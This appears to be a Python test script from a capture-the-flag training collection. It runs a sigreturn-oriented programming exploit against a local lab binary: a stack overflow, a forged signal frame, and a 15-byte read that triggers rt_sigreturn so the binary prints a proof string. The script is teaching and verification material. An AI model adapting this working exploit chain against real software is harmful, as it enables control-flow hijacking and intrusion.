from __future__ import annotations

import selectors
import struct
import subprocess

from common import BUILD, p64, symbols


binary = BUILD / "ret2srop64"
sym = symbols(binary)
FRAME_SIZE = 248


def build_frame() -> bytes:
    frame = bytearray(FRAME_SIZE)

    def put64(offset: int, value: int) -> None:
        struct.pack_into("<Q", frame, offset, value)

    put64(0, 0x6)                         # UC_SIGCONTEXT_SS | UC_STRICT_RESTORE_SS
    put64(104, 1)                         # RDI: STDOUT_FILENO
    put64(112, sym["proof_message"])      # RSI: fixed proof string
    put64(136, len(b"CTFWIKI_SROP_OK\n")) # RDX: write length
    put64(144, 1)                         # RAX: SYS_write
    put64(160, sym["srop_scratch"])       # RSP: controlled return slot
    put64(168, sym["syscall_ret"])        # RIP: syscall; ret
    put64(176, 0x202)                     # EFLAGS
    put64(184, 0x002B000000000033)        # CS=0x33, GS=FS=0, SS=0x2b
    return bytes(frame)


def read_line(process: subprocess.Popen[bytes], timeout: float = 3.0) -> bytes:
    assert process.stdout is not None
    selector = selectors.DefaultSelector()
    selector.register(process.stdout, selectors.EVENT_READ)
    ready = selector.select(timeout)
    selector.close()
    if not ready:
        raise TimeoutError("target did not reach the next SROP stage")
    return process.stdout.readline()


def run() -> tuple[int, str]:
    process = subprocess.Popen(
        [str(binary)], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT, bufsize=0
    )
    assert process.stdin is not None and process.stdout is not None
    output = bytearray()
    try:
        output.extend(read_line(process))

        # 64-byte buffer + saved RBP, then stage_read, syscall_ret and the frame.
        payload = b"A" * 72 + p64(sym["stage_read"]) + p64(sym["syscall_ret"])
        payload += build_frame()
        process.stdin.write(payload)
        process.stdin.flush()

        prompt = read_line(process)
        output.extend(prompt)
        if b"stage2 ready" not in prompt:
            raise RuntimeError(f"unexpected target prompt: {prompt!r}")

        # Exactly 15 bytes make read() return RAX=15, the x86-64 rt_sigreturn number.
        process.stdin.write(p64(sym["finish"]) + b"B" * 7)
        process.stdin.flush()
        process.stdin.close()
        status = process.wait(timeout=3)
        output.extend(process.stdout.read())
        return status, output.decode("utf-8", errors="replace")
    except Exception:
        process.kill()
        process.wait()
        raise


status, output = run()
print(output, end="" if output.endswith("\n") else "\n")
if "CTFWIKI_SROP_OK" not in output or status != 0:
    raise SystemExit(f"[FAIL] ret2srop: marker/status mismatch (exit={status})")
print(f"[PASS] ret2srop: observed CTFWIKI_SROP_OK (exit={status})")
